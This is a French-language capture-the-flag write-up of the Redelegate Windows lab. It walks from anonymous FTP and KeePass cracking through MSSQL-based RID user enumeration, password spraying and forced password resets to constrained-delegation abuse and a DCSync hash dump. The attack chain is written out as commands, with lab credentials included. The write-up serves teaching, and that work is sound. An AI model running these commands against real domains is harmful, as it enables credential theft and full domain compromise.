Redelegate est une machine Windows de difficulté élevée. L'attaque débute par un accès FTP anonyme permettant de télécharger des fichiers de base de données KeePass sensibles. L'attaquant découvre ensuite que les identifiants contenus dans la base de données sont valides pour une connexion locale MSSQL, ce qui lui permet d'énumérer les SID et de mener une attaque de type « password spraying ». En tant que membre du groupe HelpDesk, le compte utilisateur compromis « Marie.Curie » dispose d'un droit de modification forcée du mot de passe (« User-Force-Change-Password ») sur le compte « Helen.Frost » ; ce dernier possède les privilèges nécessaires pour établir une session PowerShell à distance (PS Remoting) vers le contrôleur de domaine. Le compte « Helen.Frost » détient également le privilège « SeEnableDelegationPrivilege » et un contrôle total sur le compte machine « FS01$ », ce qui permet concrètement à l'attaquant de modifier l'attribut LDAP « msDS-AllowedToDelegateTo », de changer le mot de passe de l'objet ordinateur et de réaliser une attaque par délégation contrainte.

## Reconnaissance

### Nmap

```powershell
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
| ftp-syst: 
|_  SYST: Windows_NT
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 10-20-24  01:11AM                  434 CyberAudit.txt
| 10-20-24  05:14AM                 2622 Shared.kdbx
|_10-20-24  01:26AM                  580 TrainingAgenda.txt
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows Server
|_http-server-header: Microsoft-IIS/10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-29 19:48:50Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: redelegate.vl0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
|_ms-sql-info: ERROR: Script execution failed (use -d to debug)
|_ms-sql-ntlm-info: ERROR: Script execution failed (use -d to debug)
|_ssl-date: 2026-07-29T19:49:58+00:00; -2s from scanner time.
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Issuer: commonName=SSL_Self_Signed_Fallback
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-07-29T19:41:17
| Not valid after:  2056-07-29T19:41:17
| MD5:   0e086e6dcaaeb49b4441c3a17aeee9a3
|_SHA-1: fd3af1b8e62fcbeaad7db24066301654b685467c
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: redelegate.vl0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: REDELEGATE
|   NetBIOS_Domain_Name: REDELEGATE
|   NetBIOS_Computer_Name: DC
|   DNS_Domain_Name: redelegate.vl
|   DNS_Computer_Name: dc.redelegate.vl
|   DNS_Tree_Name: redelegate.vl
|   Product_Version: 10.0.20348
|_  System_Time: 2026-07-29T19:49:50+00:00
|_ssl-date: 2026-07-29T19:49:58+00:00; -2s from scanner time.
| ssl-cert: Subject: commonName=dc.redelegate.vl
| Issuer: commonName=dc.redelegate.vl
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-07-28T19:38:38
| Not valid after:  2027-01-27T19:38:38
| MD5:   225be96b9aabf6b17cec3e3ae0bb3177
|_SHA-1: 5d57456143af9f0127d4e4f4a65f7694e6264e46
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49932/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
|_ssl-date: 2026-07-29T19:49:58+00:00; -2s from scanner time.
|_ms-sql-ntlm-info: ERROR: Script execution failed (use -d to debug)
|_ms-sql-info: ERROR: Script execution failed (use -d to debug)
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Issuer: commonName=SSL_Self_Signed_Fallback
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-07-29T19:41:17
| Not valid after:  2056-07-29T19:41:17
| MD5:   0e086e6dcaaeb49b4441c3a17aeee9a3
|_SHA-1: fd3af1b8e62fcbeaad7db24066301654b685467c
64604/tcp open  msrpc         Microsoft Windows RPC
64605/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
64607/tcp open  msrpc         Microsoft Windows RPC
64608/tcp open  msrpc         Microsoft Windows RPC
64611/tcp open  msrpc         Microsoft Windows RPC
64618/tcp open  msrpc         Microsoft Windows RPC
64629/tcp open  msrpc         Microsoft Windows RPC
64633/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-07-29T19:49:51
|_  start_date: N/A
|_clock-skew: mean: -2s, deviation: 0s, median: -2s
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required

NSE: Script Post-scanning.
Initiating NSE at 20:50
Completed NSE at 20:50, 0.00s elapsed
Initiating NSE at 20:50
Completed NSE at 20:50, 0.00s elapsed
Initiating NSE at 20:50
Completed NSE at 20:50, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 156.35 seconds
           Raw packets sent: 72982 (3.211MB) | Rcvd: 72945 (2.918MB)

```

La sortie nmap nous montre que c’est un controller de domaine avec le host DC pour le domaine redelegate.vl

```powershell
FQDN: dc.redelegate.vl
DNS domain: redelegate.vl
NetBIOS computer name: DC
Domain SID: S-1-5-21-4024337825-2033394866-2055507597
```

```powershell
21 # ftp
80 # Service web.
53 # Serice DNS ouvert sur ce port et donc un transfert de zone est envisageable
88 # Service Kerberos
135 # Acceuil le service RPC
139/389 # Ldap
445 # Sercice smb
1433 #Service SQL server 
5985 #Service WinRM pour un accès distant après avoir compromis un compte dans le domaine
 
```

### 21 | FTP

Vu que le service ftp est ouvert, nous avons testé un accès anomyme pour voir si l’on peut se connecter et récupérer quelque chose

```powershell
ftp anonymous@dc.redelegate.vl 
binary
prompt off
mget *
```

![](images/image-343.png)

L’accès anonyme, nous a permit de tomber sur Trois fichiers. l’un deux est une base de données. 

NB: Un fichier `.kdbx` est une base de données KeePass (gestionnaire de mots de passe) — c'est un fichier **binaire** chiffré, pas un fichier texte. Alors il faut transfère les octets tels quels, sans modification. avec Getbinary.



- Contenue du fichier cyberAudit.txt
```powershell
 OCTOBER 2024 AUDIT FINDINGS                                                                                                                                                                                                         
                                                                                                                                                                                                                                     
 [!] CyberSecurity Audit findings:                                                                                                                                                                                                   
                                                                                                                                                                                                                                     
 1) Weak User Passwords                                                                                                                                                                                                              
 2) Excessive Privilege assigned to users                                                                                                                                                                                            
 3) Unused Active Directory objects                                                                                                                                                                                                  
 4) Dangerous Active Directory ACLs                                                                                                                                                                                                  
                                                                                                                                                                                                                                     
 [*] Remediation steps:                                                                                                                                                                                                              
                                                                                                                                                                                                                                     
 1) Prompt users to change their passwords: DONE                                                                                                                                                                                     
 2) Check privileges for all users and remove high privileges: DONE                                                                                                                                                                  
 3) Remove unused objects in the domain: IN PROGRESS                                                                                                                                                                                 
 4) Recheck ACLs: IN PROGRESS   
```
	- On voit un document qui parle d”un audit de sécurité. Bon pour le moment on garde un oeil sur cela
- Contenu de Training Agenda.txt
```powershell
MPLOYEE CYBER AWARENESS TRAINING AGENDA (OCTOBER 2024)                                                                                                                                                                             
                                                                                                                                                                                                                                     
 Friday 4th October  | 14.30 - 16.30 - 53 attendees                                                                                                                                                                                  
 "Don't take the bait" - How to better understand phishing emails and what to do when you see one                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        
 Friday 11th October | 15.30 - 17.30 - 61 attendees                                                                                                                                                                                  
 "Social Media and their dangers" - What happens to what you post online?                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               
Friday 18th October | 11.30 - 13.30 - 7 attendees                                                                                                                                                                                   
 "Weak Passwords" - Why "SeasonYear!" is not a good password                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            
 Friday 25th October | 9.30 - 12.30 - 29 attendees                                                                                                                                                                                   
 "What now?" - Consequences of a cyber attack and how to mitigate them    
```
	- Un tombe sur une indice. Pour l’instant, on le met de côté.
- Et maintenant le fichier de base de donnés qu’on va essayer de cracker avec John. 
```powershell
keepass2john Shared.kdbx > Shared.hash
```
	- Avec le wordlist habituel, nous n’avons pas pu extraire
	- Avec l’indice SeasonYear!, nous savons le type de mot de passe et l’année. Dans une années les différentes saisons sont :  Spring,Summer,Autumn,Fall,Winter. E
```bash
#!/usr/bin/env python3
# gen_seasons_with_fall.py

seasons = ["Spring", "Summer", "Autumn", "Fall", "Winter"]
symbol = "!"
start_year = 2010
end_year = 2030

out_path = "season_years.txt"

with open(out_path, "w", encoding="utf-8") as f:
    for year in range(start_year, end_year + 1):
        for season in seasons:
            f.write(f"{season}{year}{symbol}\n")

print(f"Wrote {(end_year - start_year + 1) * len(seasons)} lines to {out_path}")


```

Maintenant crquer le mot de passe en utilisant le nouveau fichier de mot de passe
![](images/image-344.png)

- Nous avons à présent le mot de passe de la base de données. on peut donc se connecter et voir ce qui il y dedans
```powershell
keepassxc-cli export -f csv Shared.kdbx > Shared.csv
```
![](images/image-345.png)
```powershell
Group","Title","Username","Password","URL","Notes","TOTP","Icon","Last Modified","Created"
 "Shared/IT","FTP","FTPUser","SguPZBKdRyxWzvXRWy6U","","Deprecated","","0","2024-10-20T07:56:58Z","2024-10-20T07:56:20Z"
 "Shared/IT","FS01 Admin","Administrator","Spdv41gg4BlBgSYIW1gF","","","","0","2024-10-20T07:57:21Z","2024-10-20T07:57:02Z"
 "Shared/IT","WEB01","WordPress Panel","cn4KOEgsHqvKXPjEnSD9","","","","0","2024-10-20T08:00:25Z","2024-10-20T07:57:24Z"
 "Shared/IT","SQL Guest Access","SQLGuest","zDPBpaF4FywlqIv11vii","","","","0","2024-10-20T08:27:09Z","2024-10-20T08:26:48Z"
 "Shared/HelpDesk","KeyFob Combination","","22331144","","","","0","2024-10-20T12:12:32Z","2024-10-20T12:12:09Z"
 "Shared/Finance","Timesheet Manager","Timesheet","hMFS4I0Kj8Rcd62vqi5X","","","","0","2024-10-20T12:14:18Z","2024-10-20T12:13:30Z"
 "Shared/Finance","Payrol App","Payroll","cVkqz4bCM7kJRSNlgx2G","","","","0","2024-10-20T12:14:11Z","2024-10-20T12:13:50Z"
```
    Nous avons donc une les crédentiales. Dans notre énumérations, nous avons découvert qu’il y un serveur sql qui tourne sur le DC. Validons d’avord ses identifiants avec netexec
```powershell
netexec mssql dc.redelegate.vl -u SQLGuest -p 'zDPBpaF4FywlqIv11vii' --local-auth
```
![](images/image-346.png)
    Ces identifians sont valide et donc on peut de connecter au serveur avec impacket
```powershell
mssqlclient.py redelegate.vl/SQLGuest:'zDPBpaF4FywlqIv11vii'@'10.129.234.50' -target-ip $target -dc-ip $target
```
![](images/image-347.png)
    Une fois connecté, nous avons vérfions si l’user procède des doits étendus avc xp_dirtree. UNe fois cela confirmé nous avons mis notre poste en écourte avec responders et forcer une authentification vers notre poste. Cela nous a permit de capturer un hash NTLM du server
![](images/image-348.png)
![](images/image-349.png)
    Nous avons essayé de cracquer ce hash mais nous n’avons pa pu. 
    Notre but ici, c’est de pouvoir lister les users du domaine. 
		- Etape1: selectionner le domaine
```powershell
select DEFAULT_DOMAIN() as mydomain;
```
![](images/image-350.png)
		- Etape 2: Obtenir le SID du domaine en penant un groupe. Ici on a choisi le groupe Domain Admins
```powershell
select SUSER_SID('REDELEGATE\Domain Admins');
```
![](images/image-351.png)
		- Etape3:Supprimer le rid(00020000)
			Et donc le sid devient 010500000000000515000000a185deefb22433798d8e847a 
		- Etape 4: Utiliser le script suivant pour forcer les compts utilisateurs
```powershell
#!/bin/bash

SID_BASE="010500000000000515000000a185deefb22433798d8e847a"

for RID in {1000..1500}; do
    HEX_RID=$(python3 -c "import struct; print(struct.pack('<I', ${RID}).hex())")
    SID="${SID_BASE}${HEX_RID}"
    RES=$(mssqlclient.py SQLGuest:zDPBpaF4FywlqIv11vii@dc.redelegate.vl -file <( echo "select SUSER_SNAME(0x${SID});") 2>&1 | sed -n '/^----/{n;p;}')
    echo -n $'\r'"${RID}: ${RES}"
    [[ "$(echo "$RES" | xargs)" != "NULL" ]] && echo
done
```
			- NB:Ce script effectue une **énumération d'utilisateurs Windows via un serveur MSSQL**, en exploitant la fonction `SUSER_SNAME()` de SQL Server pour résoudre des SIDs (Security Identifiers) en noms de comptes.
![](images/image-352.png)
        Nous avons pu extraire ces users. Maintenant nous l’avons validé avec Kerbrute pour voir qui sont ceux valides sur le DC
```powershell
kerbrute userenum --dc $target -d redelegate.vl users.txt
kerbrute userenum --dc $target -d redelegate.vl users.txt | awk '/VALID USERNAME/ {split($NF,a,"@"); print a[1]}'

```
![](images/image-353.png)
        Tous les users sont valide. 
        Une fois nous avons validé les users. Nous faison un password spraying avec le fichier contenant toutes les mots de passe que nous avons trouvé jusque là pour trouver des crédentilaes valide.
```powershell
netexec ldap $target -u users.txt -p password.txt --continue-on-success
```
        Nous avpns pu découvert les identifiants suivantes
![](images/image-354.png)
```powershell
Marie.Curie:Fall2024!
```
        Avec cela nous pouvons collecter les données bloodhound
```powershell
bloodhound-python -u Marie.Curie -p 'Fall2024!' -d redelegate.vl -dc dc.redelegate.vl -ns $target -c All --zip
```
![](images/image-355.png)
    Marie curie possède un ForceChangePassword sur Helen qui lui a son tour possède un GerenicAll sur FS01 (possible d’un kerberoasting)
	- Maintenant changeons le mot de passe de Helen
```powershell
bloodyAD -u 'Marie.Curie' -p 'Fall2024!' -d 'redelegate.vl' --host $target  set password 'Helen.Frost' 'Password123'
```
![](images/image-356.png)
![](images/image-357.png)
        Il appartient ou goupe RM, alors on peut se connecter sur le DC
![](images/image-358.png)
    Et voilà notre premier flag. 
    Maintenant listons les privilège de l’user
![](images/image-359.png)
    Il possède le SeEnableDelegationPrivilege, ce qui permet  de modifier l'indicateur TRUSTED_FOR_DELEGATION des objets AD. 
	- Vérifions le nombre de machine que peut créer Helen
```powershell
netexec ldap $target -u helen.frost -p 'Password123' -d redelegate.vl -M maq
```
![](images/image-360.png)
    Le compteur à zéro montre qu’on ne peut effectuer une délégation sans controle. Alors procédons à celle avec contrôle.
![](images/WhatsApp_Image_2026-08-12_at_11.37.56_AM.jpeg)
	- Etape 1: Changer le mot de passe du compte qu’on contrôle.avec le droit GenericAll qu’on possède sur FS01$ 
```powershell
bloodyAD -d redelegate.vl -u helen.frost -p 'Password123' --host dc.redelegate.vl set password 'FS01$' 'P@ssword123'
```
![](images/image-361.png)
	- Etape 2: **Set msDS-AllowedToDelegateTo to Target SPN**
		Inscrivons dans l’attribut msDS-AllowedToDelegateTo, le droit de déléguer vers le service ldap. 
```powershell
bloodyAD -d redelegate.vl -u helen.frost -p 'Password123' --host dc.redelegate.vl set object 'CN=FS01,CN=COMPUTERS,DC=REDELEGATE,DC=VL' 'msDS-AllowedToDelegateTo' -v 'ldap/dc.redelegate.vl'
```
![](images/image-362.png)
	- Etape 3: **Set TRUSTED_TO_AUTHENTICATE_FOR_DELEGATION Flag**
```powershell
bloodyAD -d redelegate.vl -u helen.frost -p 'Password123' --host dc.redelegate.vl add uac 'FS01$' -f TRUSTED_TO_AUTH_FOR_DELEGATION
```
![](images/image-363.png)
![](images/image-364.png)
        On voit que FS01 est maintenant configuré avec la délégation contrainte avec protocole de transition. 
	- Etape 4: **Request a Service Ticket**
```powershell
getST.py 'redelegate.vl/FS01$:P@ssword123' -dc-ip 10.129.234.50 -spn 'ldap/dc.redelegate.vl' -impersonate 'dc'
```
![](images/image-365.png)
	- Etape 5: **Secrets Dump pour faire l’attaque DCSynch**
```powershell
#Exporte la variable d'environnement
export KRB5CCNAME='dc@ldap_dc.redelegate.vl@REDELEGATE.VL.ccache'
#Vérifie que le ticket est bien chargé
klist
#DCSync — extraction de tous les hashs du domaine
secretsdump.py -k -no-pass redelegate.vl/'DC$'@DC.redelegate.vl

KRB5CCNAME=dc@ldap_dc.redelegate.vl@REDELEGATE.VL.ccache secretsdump.py -k -no-pass dc.redelegate.vl
```
![](images/image-366.png)
        Une fois nous les hashs obtenu, on extrait celui de l’admin et on se connecte sur le domaine. 
![](images/image-367.png)
        
        Et voilà notre flag
